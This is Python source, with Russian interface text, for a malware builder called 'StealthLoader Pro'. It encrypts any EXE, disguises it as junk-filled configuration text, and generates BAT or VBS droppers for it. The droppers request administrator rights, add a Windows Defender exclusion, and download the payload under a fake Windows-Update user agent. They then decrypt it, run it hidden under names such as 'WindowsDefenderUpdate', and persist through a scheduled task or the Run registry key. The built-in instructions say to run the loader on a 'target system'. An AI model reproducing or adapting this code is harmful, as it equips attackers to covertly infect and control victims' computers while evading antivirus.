#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
STEALTHLOADER PRO v2.6 - DUAL FORMAT
Поддержка .txt и .bin форматов payload
"""

import base64
import os
import sys
import tkinter as tk
from tkinter import filedialog, messagebox, ttk, scrolledtext
import subprocess
import shutil
import random
import string
import json
import hashlib
import zipfile
import tempfile
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes

# ===== КОНСТАНТЫ =====
class Config:
    APP_NAME = "StealthLoader Pro"
    VERSION = "2.6.0"
    
    # Форматы payload
    FORMAT_TXT = "txt"
    FORMAT_BIN = "bin"
    
    # Настройки
    DECOY_NAMES = [
        "WindowsDefenderUpdate",
        "NvidiaDisplayService", 
        "AdobeGCInvoker",
        "JavaAutoUpdater"
    ]

config = Config()

# ===== УТИЛИТЫ =====
class Utilities:
    @staticmethod
    def generate_random_string(length=12):
        chars = string.ascii_letters + string.digits
        return ''.join(random.choices(chars, k=length))
    
    @staticmethod
    def get_file_hash(filepath):
        hasher = hashlib.sha256()
        with open(filepath, 'rb') as f:
            for chunk in iter(lambda: f.read(4096), b''):
                hasher.update(chunk)
        return hasher.hexdigest()

# ===== СИСТЕМА ШИФРОВАНИЯ =====
class EncryptionSystem:
    def __init__(self):
        self.key = get_random_bytes(32)
        self.iv = get_random_bytes(16)
    
    def encrypt_file(self, input_file):
        with open(input_file, 'rb') as f:
            plaintext = f.read()
        
        cipher = AES.new(self.key, AES.MODE_CBC, self.iv)
        padded_data = pad(plaintext, AES.block_size)
        ciphertext = cipher.encrypt(padded_data)
        
        file_hash = hashlib.sha256(plaintext).hexdigest()
        
        return {
            'metadata': {
                'original_name': os.path.basename(input_file),
                'original_size': len(plaintext),
                'hash': file_hash,
                'timestamp': datetime.now().isoformat()
            },
            'iv': base64.b64encode(self.iv).decode('utf-8'),
            'data': base64.b64encode(ciphertext).decode('utf-8'),
            'key': base64.b64encode(self.key).decode('utf-8')
        }

# ===== ГЕНЕРАТОР PAYLOAD (ДВОЙНОЙ ФОРМАТ) =====
class PayloadGenerator:
    def create_payload_txt(self, encrypted_package, output_file):
        """Создание payload в .txt формате (старый стиль с мусором)"""
        
        # Основные зашифрованные данные
        json_str = json.dumps(encrypted_package)
        
        # Генерация обфусцирующего мусора
        garbage = self._generate_garbage_lines(10)
        comments = self._generate_comment_lines(8)
        
        # Сборка файла
        lines = []
        
        # Верхний мусор
        lines.extend(garbage[:3])
        
        # Комментарии
        lines.extend(comments[:2])
        
        # Заголовок
        lines.append("// ===== ENCRYPTED SYSTEM DATA ===== //")
        lines.append("// DO NOT MODIFY THIS FILE //")
        lines.append("")
        
        # Основные данные (разбиваем на части для обфускации)
        chunk_size = 80
        for i in range(0, len(json_str), chunk_size):
            chunk = json_str[i:i+chunk_size]
            lines.append(chunk)
            
            # Добавляем случайные комментарии между чанками
            if i % 240 == 0 and i > 0:
                lines.append(random.choice(["#", "//", "REM "]) + " " + 
                           Utilities.generate_random_string(random.randint(20, 40)))
        
        lines.append("")
        
        # Нижний мусор
        lines.extend(comments[2:])
        lines.extend(garbage[3:])
        
        # Добавляем ложные инструкции
        lines.append("# Этот файл содержит конфигурационные данные системы")
        lines.append("// Автоматически сгенерировано, не редактировать вручную")
        
        # Сохраняем
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(lines))
        
        return output_file
    
    def create_payload_bin(self, encrypted_package, output_file):
        """Создание payload в .bin формате (структурированный JSON)"""
        with open(output_file, 'w', encoding='utf-8') as f:
            json.dump(encrypted_package, f, indent=2)
        return output_file
    
    def _generate_garbage_lines(self, count):
        """Генерация мусорных строк"""
        garbage = []
        for _ in range(count):
            line = Utilities.generate_random_string(random.randint(30, 60))
            # Иногда добавляем спецсимволы
            if random.random() > 0.7:
                line += "".join(random.choices("!@#$%^&*()_-+=[]{}|;:,.<>?", k=random.randint(3, 8)))
            garbage.append(line)
        return garbage
    
    def _generate_comment_lines(self, count):
        """Генерация строк-комментариев"""
        comment_chars = ["#", "//", "REM ", ";", "'"]
        comments = []
        for _ in range(count):
            char = random.choice(comment_chars)
            text = " ".join([Utilities.generate_random_string(random.randint(4, 8)) 
                           for _ in range(random.randint(3, 6))])
            comments.append(f"{char} {text}")
        return comments

# ===== ГЕНЕРАТОР ЛОАДЕРОВ (ДВОЙНАЯ ПОДДЕРЖКА) =====
class LoaderGenerator:
    @staticmethod
    def generate_bat_loader(payload_url, encryption_key_base64, iv_base64, payload_format="txt"):
        """Генерация BAT лоадера с поддержкой обоих форматов"""
        
        loader_name = random.choice(config.DECOY_NAMES)
        var_prefix = Utilities.generate_random_string(4).upper()
        
        # Разные методы парсинга для разных форматов
        if payload_format == "txt":
            parsing_section = f'''
REM ===== ПАРСИНГ .TXT ФАЙЛА =====
set {var_prefix}_ENCRYPTED=
for /f "usebackq tokens=*" %%a in ("!{var_prefix}_TEMP!") do (
    set "line=%%a"
    set "clean_line=!line: =!"
    
    REM Пропускаем комментарии и пустые строки
    if not "!clean_line!"=="" (
        if not "!clean_line:~0,1!"=="#" ^
           if not "!clean_line:~0,2!"=="//" ^
           if not "!clean_line:~0,4!"=="REM " ^
           if not "!clean_line:~0,1!"==";" ^
           if not "!clean_line:~0,1!"=="'" (
            
            REM Ищем строки похожие на Base64
            echo !clean_line! | findstr /r "^[A-Za-z0-9+/][A-Za-z0-9+/]*=*$" >nul
            if !errorlevel! equ 0 (
                if "!{var_prefix}_ENCRYPTED!"=="" set {var_prefix}_ENCRYPTED=!clean_line!
            )
        )
    )
)
'''
        else:  # bin format
            parsing_section = f'''
REM ===== ПАРСИНГ .BIN ФАЙЛА (JSON) =====
set {var_prefix}_JSON=
for /f "usebackq delims=" %%a in ("!{var_prefix}_TEMP!") do (
    set {var_prefix}_JSON=%%a
)

if defined {var_prefix}_JSON (
    powershell -Command "try {{
        $json = '!{var_prefix}_JSON!' | ConvertFrom-Json;
        $encrypted = $json.data;
        $iv = $json.iv;
        Write-Output $encrypted;
        Write-Output $iv;
    }} catch {{ exit 1 }}" > "!{var_prefix}_TEMP!_parsed"
    
    set /p {var_prefix}_ENCRYPTED=<"!{var_prefix}_TEMP!_parsed"
    set /p {var_prefix}_IV=<"!{var_prefix}_TEMP!_parsed"
    del "!{var_prefix}_TEMP!_parsed"
)
'''
        
        bat_template = f'''@echo off
setlocal EnableDelayedExpansion
chcp 65001 >nul
title System Update Service

REM ===== ПРОВЕРКА АДМИНИСТРАТОРА =====
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo Requesting administrator permissions...
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\\Elevate.vbs"
    echo UAC.ShellExecute "%~s0", "", "", "runas", 1 >> "%temp%\\Elevate.vbs"
    "%temp%\\Elevate.vbs"
    del "%temp%\\Elevate.vbs"
    exit /b
)

REM ===== НАСТРОЙКА ПЕРЕМЕННЫХ =====
set {var_prefix}_URL="{payload_url}"
set {var_prefix}_TEMP=%temp%\\{Utilities.generate_random_string(8)}.tmp
set {var_prefix}_WORKDIR=%ProgramData%\\{Utilities.generate_random_string(8)}

REM ===== СОЗДАНИЕ РАБОЧЕЙ ПАПКИ =====
if not exist "!{var_prefix}_WORKDIR!" mkdir "!{var_prefix}_WORKDIR!"
attrib +h +s "!{var_prefix}_WORKDIR!" >nul 2>&1

REM ===== ИСКЛЮЧЕНИЕ В DEFENDER =====
powershell -Command "Add-MpPreference -ExclusionPath '!{var_prefix}_WORKDIR!' -ErrorAction SilentlyContinue"

REM ===== СКАЧИВАНИЕ PAYLOAD =====
echo Downloading system update...
powershell -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; ^
    `$web = New-Object Net.WebClient; ^
    `$web.Headers.Add('User-Agent', 'Windows-Update-Agent/10.0'); ^
    `$web.DownloadString('!{var_prefix}_URL!') | Out-File -Encoding UTF8 '!{var_prefix}_TEMP!'"

if not exist "!{var_prefix}_TEMP!" (
    echo Error: Failed to download update
    pause
    exit /b 1
)

{parsing_section}

REM ===== ДЕШИФРОВАНИЕ И ЗАПУСК =====
if defined {var_prefix}_ENCRYPTED (
    powershell -Command "try {{
        `$encrypted = [Convert]::FromBase64String('!{var_prefix}_ENCRYPTED!');
        
        {'`$iv = [Convert]::FromBase64String(`"!{var_prefix}_IV!`");' if payload_format == 'bin' else f'`$iv = [Convert]::FromBase64String(`"{iv_base64}`");'}
        `$key = [Convert]::FromBase64String('{encryption_key_base64}');
        
        `$aes = New-Object System.Security.Cryptography.AesManaged;
        `$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC;
        `$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7;
        `$aes.Key = `$key;
        `$aes.IV = `$iv;
        
        `$decryptor = `$aes.CreateDecryptor();
        `$decrypted = `$decryptor.TransformFinalBlock(`$encrypted, 0, `$encrypted.Length);
        
        `$exePath = '!{var_prefix}_WORKDIR!\\{loader_name}.exe';
        [System.IO.File]::WriteAllBytes(`$exePath, `$decrypted);
        
        attrib +h +s `$exePath;
        Start-Process -FilePath `$exePath -WindowStyle Hidden;
        
        echo Update installed successfully
    }} catch {{
        echo Error: Failed to install update
        exit 1
    }}"
)

REM ===== АВТОЗАГРУЗКА =====
schtasks /create /tn "{loader_name}" ^
    /tr "'!{var_prefix}_WORKDIR!\\{loader_name}.exe'" ^
    /sc onlogon /ru System /f >nul 2>&1

if %errorlevel% neq 0 (
    reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" ^
        /v "{loader_name}" ^
        /t REG_SZ ^
        /d "'!{var_prefix}_WORKDIR!\\{loader_name}.exe'" ^
        /f >nul 2>&1
)

REM ===== ОЧИСТКА =====
if exist "!{var_prefix}_TEMP!" del "!{var_prefix}_TEMP!" >nul 2>&1
attrib +h "%~f0" >nul 2>&1

echo.
echo {loader_name} has been installed successfully.
echo The service will start automatically on next login.
timeout /t 5 >nul
exit /b 0
'''
        
        return bat_template
    
    @staticmethod
    def generate_vbs_loader(payload_url, encryption_key_base64, iv_base64, payload_format="txt"):
        """Генерация VBS лоадера с поддержкой обоих форматов"""
        
        loader_name = random.choice(config.DECOY_NAMES)
        
        if payload_format == "txt":
            parsing_code = '''
    ' Поиск Base64 строки в .txt файле
    arrLines = Split(strContent, vbNewLine)
    For i = 0 To UBound(arrLines)
        strLine = Trim(arrLines(i))
        
        ' Пропускаем комментарии и пустые строки
        If strLine <> "" Then
            If Left(strLine, 1) <> "#" And _
               Left(strLine, 2) <> "//" And _
               Left(strLine, 4) <> "REM " And _
               Left(strLine, 1) <> ";" And _
               Left(strLine, 1) <> "'" Then
                
                ' Проверяем, похоже ли на Base64
                If IsBase64(strLine) Then
                    strEncryptedData = strLine
                    Exit For
                End If
            End If
        End If
    Next
'''
        else:  # bin format
            parsing_code = f'''
    ' Парсинг .bin файла (JSON)
    Set objJSON = CreateObject("Scripting.Dictionary")
    On Error Resume Next
    Set objJSON = GetObject("{{" & strContent & "}}")
    On Error GoTo 0
    
    If objJSON.Count > 0 Then
        strEncryptedData = objJSON("data")
        strIV = objJSON("iv")
    Else
        ' Альтернативный метод парсинга JSON
        strEncryptedData = ExtractJSONValue(strContent, "data")
        strIV = ExtractJSONValue(strContent, "iv")
    End If
'''
        
        vbs_template = f'''Option Explicit
' {loader_name} - System Update Service

Dim objShell, objFSO, objHTTP, objStream
Dim strURL, strTempFile, strWorkDir, strExePath
Dim strEncryptedData, strIV, strKey
Dim strContent

' Инициализация
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objHTTP = CreateObject("MSXML2.XMLHTTP")
Set objStream = CreateObject("ADODB.Stream")

' Настройка путей
strURL = "{payload_url}"
strTempFile = objShell.ExpandEnvironmentStrings("%TEMP%") & "\\update_" & Right("00000000" & Hex(Rnd * &HFFFFFFFF), 8) & ".tmp"
strWorkDir = objShell.ExpandEnvironmentStrings("%ProgramData%") & "\\" & "{Utilities.generate_random_string(8)}"
strExePath = strWorkDir & "\\{loader_name}.exe"
strKey = "{encryption_key_base64}"
strIV = "{iv_base64}"

' Проверка прав администратора
If Not IsAdmin() Then
    ElevateUAC
    WScript.Quit
End If

' Создание рабочей папки
If Not objFSO.FolderExists(strWorkDir) Then
    objFSO.CreateFolder strWorkDir
End If

' Скачивание payload
objHTTP.Open "GET", strURL, False
objHTTP.setRequestHeader "User-Agent", "Windows-Update-Agent/10.0"
objHTTP.Send

If objHTTP.Status = 200 Then
    objStream.Open
    objStream.Type = 1
    objStream.Write objHTTP.responseBody
    objStream.SaveToFile strTempFile, 2
    objStream.Close
    
    ' Чтение файла
    Set objFile = objFSO.OpenTextFile(strTempFile, 1, False, -1)
    strContent = objFile.ReadAll
    objFile.Close
    
    ' Извлечение зашифрованных данных
{parsing_code}
    
    If strEncryptedData <> "" Then
        ' Дешифрование и запуск
        Dim strPSCommand
        
        If strIV = "" Then
            strIV = "{iv_base64}"
        End If
        
        strPSCommand = "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""& {{" & _
            "$enc = [Convert]::FromBase64String('" & strEncryptedData & "'); " & _
            "$key = [Convert]::FromBase64String('" & strKey & "'); " & _
            "$iv = [Convert]::FromBase64String('" & strIV & "'); " & _
            "$aes = New-Object System.Security.Cryptography.AesManaged; " & _
            "$aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'; " & _
            "$aes.Key = $key; $aes.IV = $iv; " & _
            "$dec = $aes.CreateDecryptor(); " & _
            "$decrypted = $dec.TransformFinalBlock($enc, 0, $enc.Length); " & _
            "[System.IO.File]::WriteAllBytes('" & strExePath & "', $decrypted); " & _
            "Start-Process -FilePath '" & strExePath & "' -WindowStyle Hidden; " & _
            "}}"""
        
        objShell.Run strPSCommand, 0, True
        
        ' Настройка автозагрузки
        If objFSO.FileExists(strExePath) Then
            objShell.Run "attrib +h +s """ & strWorkDir & """", 0, True
            objShell.Run "attrib +h +s """ & strExePath & """", 0, True
            
            objShell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\" & "{loader_name}", _
                Chr(34) & strExePath & Chr(34), "REG_SZ"
        End If
    End If
    
    ' Очистка
    objFSO.DeleteFile strTempFile, True
End If

' Очистка объектов
Set objShell = Nothing
Set objFSO = Nothing
Set objHTTP = Nothing
Set objStream = Nothing

WScript.Quit

' ===== ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ =====
Function IsAdmin()
    On Error Resume Next
    IsAdmin = False
    CreateObject("WScript.Shell").Run "net session", 0, True
    If Err.Number = 0 Then IsAdmin = True
    Err.Clear
End Function

Function IsBase64(str)
    Dim regex
    Set regex = New RegExp
    regex.Pattern = "^[A-Za-z0-9+/]*={{0,2}}$"
    regex.IgnoreCase = True
    IsBase64 = regex.Test(str) And Len(str) > 50
End Function

Function ExtractJSONValue(jsonStr, key)
    Dim regex, matches
    Set regex = New RegExp
    regex.Pattern = """{key}"":\s*""([^""]+)"""
    regex.Global = True
    regex.IgnoreCase = True
    
    Set matches = regex.Execute(jsonStr)
    If matches.Count > 0 Then
        ExtractJSONValue = matches(0).SubMatches(0)
    Else
        ExtractJSONValue = ""
    End If
End Function

Sub ElevateUAC()
    Dim strScript
    strScript = "Set UAC = CreateObject(""Shell.Application"")" & vbCrLf & _
                "UAC.ShellExecute ""wscript.exe"", """"" & Chr(34) & WScript.ScriptFullName & Chr(34) & """", """", ""runas"", 1"
    
    Dim objTempFile
    Set objTempFile = objFSO.CreateTextFile(strTempFile & "_elevate.vbs", True)
    objTempFile.Write strScript
    objTempFile.Close
    
    objShell.Run "wscript.exe """ & strTempFile & "_elevate.vbs""", 0, True
    objFSO.DeleteFile strTempFile & "_elevate.vbs", True
End Sub
'''
        
        return vbs_template

# ===== ГРАФИЧЕСКИЙ ИНТЕРФЕЙС =====
class StealthLoaderGUI:
    def __init__(self, root):
        self.root = root
        self.setup_window()
        self.create_widgets()
        self.encryption = None
        self.current_payload = None
        
    def setup_window(self):
        self.root.title(f"{config.APP_NAME} v{config.VERSION}")
        self.root.geometry("850x700")
        self.root.resizable(True, True)
        
    def create_widgets(self):
        # Notebook для вкладок
        notebook = ttk.Notebook(self.root)
        notebook.pack(fill='both', expand=True, padx=10, pady=10)
        
        # Вкладка 1: Создание Payload
        self.create_payload_tab(notebook)
        
        # Вкладка 2: Создание лоадера
        self.create_loader_tab(notebook)
        
        # Статус бар
        self.status_var = tk.StringVar(value="Готов")
        status_bar = ttk.Label(self.root, textvariable=self.status_var, relief='sunken')
        status_bar.pack(side='bottom', fill='x')
        
    def create_payload_tab(self, notebook):
        tab = ttk.Frame(notebook)
        notebook.add(tab, text="Создать Payload")
        
        # Контейнер
        container = ttk.Frame(tab, padding="15")
        container.pack(fill='both', expand=True)
        
        # Выбор файла
        file_frame = ttk.LabelFrame(container, text="Выбор EXE файла", padding="10")
        file_frame.pack(fill='x', pady=10)
        
        self.file_path = tk.StringVar()
        
        file_entry_frame = ttk.Frame(file_frame)
        file_entry_frame.pack(fill='x', pady=5)
        
        ttk.Label(file_entry_frame, text="Файл:").pack(side='left')
        
        self.file_entry = ttk.Entry(file_entry_frame, textvariable=self.file_path, width=50)
        self.file_entry.pack(side='left', fill='x', expand=True, padx=5)
        
        ttk.Button(file_entry_frame, text="Обзор...", command=self.browse_file).pack(side='right')
        
        # Формат payload
        format_frame = ttk.LabelFrame(container, text="Формат payload", padding="10")
        format_frame.pack(fill='x', pady=10)
        
        self.payload_format = tk.StringVar(value=config.FORMAT_TXT)
        
        ttk.Radiobutton(format_frame, 
                       text=".TXT файл (старый формат с обфускацией)",
                       variable=self.payload_format,
                       value=config.FORMAT_TXT).pack(anchor='w', pady=2)
        
        ttk.Radiobutton(format_frame,
                       text=".BIN файл (новый JSON формат)",
                       variable=self.payload_format,
                       value=config.FORMAT_BIN).pack(anchor='w', pady=2)
        
        # Кнопка создания
        ttk.Button(container,
                  text="Создать Payload",
                  command=self.create_payload).pack(pady=20)
        
        # Результат
        result_frame = ttk.LabelFrame(container, text="Результат", padding="10")
        result_frame.pack(fill='both', expand=True)
        
        self.result_text = scrolledtext.ScrolledText(result_frame, height=15)
        self.result_text.pack(fill='both', expand=True)
        
    def create_loader_tab(self, notebook):
        tab = ttk.Frame(notebook)
        notebook.add(tab, text="Создать лоадер")
        
        container = ttk.Frame(tab, padding="15")
        container.pack(fill='both', expand=True)
        
        # URL payload
        url_frame = ttk.LabelFrame(container, text="URL Payload", padding="10")
        url_frame.pack(fill='x', pady=10)
        
        ttk.Label(url_frame, text="Ссылка на payload файл:").pack(anchor='w', pady=2)
        
        self.url_entry = ttk.Entry(url_frame, width=60)
        self.url_entry.pack(fill='x', pady=5)
        
        # Формат payload (для лоадера)
        loader_format_frame = ttk.Frame(url_frame)
        loader_format_frame.pack(fill='x', pady=5)
        
        ttk.Label(loader_format_frame, text="Формат файла:").pack(side='left')
        
        self.loader_payload_format = tk.StringVar(value=config.FORMAT_TXT)
        
        ttk.Radiobutton(loader_format_frame,
                       text=".TXT",
                       variable=self.loader_payload_format,
                       value=config.FORMAT_TXT).pack(side='left', padx=10)
        
        ttk.Radiobutton(loader_format_frame,
                       text=".BIN",
                       variable=self.loader_payload_format,
                       value=config.FORMAT_BIN).pack(side='left')
        
        # Ключи шифрования
        key_frame = ttk.LabelFrame(container, text="Ключи шифрования", padding="10")
        key_frame.pack(fill='x', pady=10)
        
        # Ключ
        key_row = ttk.Frame(key_frame)
        key_row.pack(fill='x', pady=5)
        
        ttk.Label(key_row, text="Ключ:", width=10).pack(side='left')
        self.key_entry = ttk.Entry(key_row, width=50)
        self.key_entry.pack(side='left', fill='x', expand=True, padx=5)
        
        ttk.Button(key_row, text="Показать", 
                  command=lambda: self.toggle_password(self.key_entry)).pack(side='right')
        
        # IV
        iv_row = ttk.Frame(key_frame)
        iv_row.pack(fill='x', pady=5)
        
        ttk.Label(iv_row, text="IV:", width=10).pack(side='left')
        self.iv_entry = ttk.Entry(iv_row, width=50)
        self.iv_entry.pack(side='left', fill='x', expand=True, padx=5)
        
        ttk.Button(iv_row, text="Показать",
                  command=lambda: self.toggle_password(self.iv_entry)).pack(side='right')
        
        # Тип лоадера
        type_frame = ttk.LabelFrame(container, text="Тип лоадера", padding="10")
        type_frame.pack(fill='x', pady=10)
        
        self.loader_type = tk.StringVar(value="bat")
        
        ttk.Radiobutton(type_frame,
                       text="BAT файл",
                       variable=self.loader_type,
                       value="bat").pack(anchor='w', pady=2)
        
        ttk.Radiobutton(type_frame,
                       text="VBS файл",
                       variable=self.loader_type,
                       value="vbs").pack(anchor='w', pady=2)
        
        # Кнопка создания лоадера
        ttk.Button(container,
                  text="Создать лоадер",
                  command=self.create_loader).pack(pady=20)
        
        # Предпросмотр
        preview_frame = ttk.LabelFrame(container, text="Предпросмотр кода", padding="10")
        preview_frame.pack(fill='both', expand=True)
        
        self.preview_text = scrolledtext.ScrolledText(preview_frame, height=12)
        self.preview_text.pack(fill='both', expand=True)
        
    def browse_file(self):
        filename = filedialog.askopenfilename(
            title="Выберите EXE файл",
            filetypes=[("EXE files", "*.exe"), ("All files", "*.*")]
        )
        if filename:
            self.file_path.set(filename)
            self.update_status(f"Выбран файл: {os.path.basename(filename)}")
            
    def create_payload(self):
        if not self.file_path.get():
            messagebox.showwarning("Ошибка", "Сначала выберите EXE файл!")
            return
            
        try:
            self.update_status("Шифрование файла...")
            
            # Инициализация шифрования
            self.encryption = EncryptionSystem()
            
            # Шифруем файл
            encrypted_package = self.encryption.encrypt_file(self.file_path.get())
            
            # Создаем папку для результата
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_dir = f"payload_{timestamp}"
            os.makedirs(output_dir, exist_ok=True)
            
            # Сохраняем payload в выбранном формате
            payload_generator = PayloadGenerator()
            
            if self.payload_format.get() == config.FORMAT_TXT:
                output_file = os.path.join(output_dir, "encrypted_payload.txt")
                payload_generator.create_payload_txt(encrypted_package, output_file)
                format_info = ".TXT (с обфускацией)"
            else:
                output_file = os.path.join(output_dir, "encrypted_payload.bin")
                payload_generator.create_payload_bin(encrypted_package, output_file)
                format_info = ".BIN (JSON)"
            
            # Сохраняем ключ отдельно
            key_file = os.path.join(output_dir, "key.txt")
            with open(key_file, 'w') as f:
                f.write(f"KEY: {encrypted_package['key']}\n")
                f.write(f"IV: {encrypted_package['iv']}\n")
                f.write(f"Format: {self.payload_format.get()}\n")
                f.write(f"Original: {encrypted_package['metadata']['original_name']}\n")
                f.write(f"Size: {encrypted_package['metadata']['original_size']:,} bytes\n")
                f.write(f"Hash: {encrypted_package['metadata']['hash']}\n")
                f.write(f"Timestamp: {encrypted_package['metadata']['timestamp']}\n")
            
            # Создаем инструкцию
            readme_file = os.path.join(output_dir, "README.txt")
            with open(readme_file, 'w', encoding='utf-8') as f:
                f.write(f"""PAYLOAD PACKAGE - {timestamp}
==============================

ФОРМАТ: {format_info}
ФАЙЛ: {os.path.basename(output_file)}

ИНСТРУКЦИЯ:
1. Загрузите файл '{os.path.basename(output_file)}' на ваш сервер
2. Получите прямую ссылку на этот файл
3. Используйте ключ и IV из key.txt при создании лоадера
4. Выберите правильный формат ({self.payload_format.get()}) в лоадере

ВАЖНО: Никогда не публикуйте key.txt вместе с payload!

КЛЮЧ ШИФРОВАНИЯ:
{encrypted_package['key']}

ВЕКТОР ИНИЦИАЛИЗАЦИИ (IV):
{encrypted_package['iv']}
""")
            
            # Сохраняем информацию о пакете
            self.current_payload = {
                'dir': output_dir,
                'file': output_file,
                'key': encrypted_package['key'],
                'iv': encrypted_package['iv'],
                'format': self.payload_format.get()
            }
            
            # Заполняем поля в интерфейсе
            self.key_entry.delete(0, tk.END)
            self.key_entry.insert(0, encrypted_package['key'])
            self.iv_entry.delete(0, tk.END)
            self.iv_entry.insert(0, encrypted_package['iv'])
            self.loader_payload_format.set(self.payload_format.get())
            
            # Показываем результат
            result = f"""✓ PAYLOAD УСПЕШНО СОЗДАН!

Папка: {output_dir}
Файл: {os.path.basename(output_file)}
Формат: {format_info}
Размер: {os.path.getsize(output_file):,} байт

СОЗДАННЫЕ ФАЙЛЫ:
1. {os.path.basename(output_file)} - зашифрованный payload
2. key.txt - ключи шифрования
3. README.txt - инструкция

ДЕЙСТВИЯ:
1. Загрузите {os.path.basename(output_file)} на ваш хостинг
2. Получите прямую ссылку на файл
3. Перейдите на вкладку "Создать лоадер"
4. Вставьте ссылку и ключи
5. Выберите тот же формат ({self.payload_format.get().upper()})

КЛЮЧ (сохраните!):
{encrypted_package['key']}

IV:
{encrypted_package['iv']}"""
            
            self.result_text.delete('1.0', tk.END)
            self.result_text.insert('1.0', result)
            
            self.update_status(f"Payload создан: {output_dir}")
            messagebox.showinfo("Успех", f"Payload создан в папке:\n{output_dir}")
            
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось создать payload:\n{str(e)}")
            self.update_status("Ошибка создания payload")
            
    def create_loader(self):
        url = self.url_entry.get().strip()
        key = self.key_entry.get().strip()
        iv = self.iv_entry.get().strip()
        loader_type = self.loader_type.get()
        payload_format = self.loader_payload_format.get()
        
        if not url:
            messagebox.showwarning("Ошибка", "Введите URL payload файла!")
            return
            
        if not key or not iv:
            messagebox.showwarning("Ошибка", "Введите ключ и IV шифрования!")
            return
            
        try:
            self.update_status("Создание лоадера...")
            
            if loader_type == "bat":
                code = LoaderGenerator.generate_bat_loader(url, key, iv, payload_format)
                extension = "bat"
                loader_name = "BAT"
            else:
                code = LoaderGenerator.generate_vbs_loader(url, key, iv, payload_format)
                extension = "vbs"
                loader_name = "VBS"
            
            # Показываем превью
            self.preview_text.delete('1.0', tk.END)
            self.preview_text.insert('1.0', code)
            
            # Сохраняем файл
            filename = f"stealth_loader_{Utilities.generate_random_string(6)}.{extension}"
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(code)
            
            # Информация
            info = f"""✓ {loader_name} ЛОАДЕР СОЗДАН!

Файл: {filename}
Размер: {len(code):,} байт
Тип: {loader_name}
Формат payload: .{payload_format.upper()}

ОСОБЕННОСТИ:
• Поддержка формата .{payload_format.upper()}
• Проверка прав администратора
• Обход UAC при необходимости
• Исключение в Windows Defender
• Автозагрузка через планировщик
• Скрытие рабочих файлов

ИНСТРУКЦИЯ:
1. Запустите {filename} на целевой системе
2. Лоадер запросит права администратора
3. Payload будет скачан с: {url[:50]}...
4. Файл будет расшифрован и запущен
5. Система добавится в автозагрузку

ПРИМЕЧАНИЕ:
• Payload должен быть в формате .{payload_format}
• Должен быть доступ к интернету
• Ключи должны совпадать с использованными при шифровании"""
            
            messagebox.showinfo("Успех", f"{loader_name} лоадер создан!\n\nФайл: {filename}")
            self.update_status(f"Лоадер создан: {filename}")
            
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось создать лоадер:\n{str(e)}")
            self.update_status("Ошибка создания лоадера")
            
    def toggle_password(self, entry):
        current = entry.cget('show')
        entry.config(show='' if current == '*' else '*')
        
    def update_status(self, message):
        self.status_var.set(f"[{datetime.now().strftime('%H:%M:%S')}] {message}")
        self.root.update()

# ===== ЗАПУСК =====
def main():
    # Проверка библиотек
    try:
        from Crypto.Cipher import AES
    except ImportError:
        print("ERROR: Установите pycryptodome: pip install pycryptodome")
        input("Нажмите Enter для выхода...")
        return
        
    # Запуск GUI
    root = tk.Tk()
    app = StealthLoaderGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()
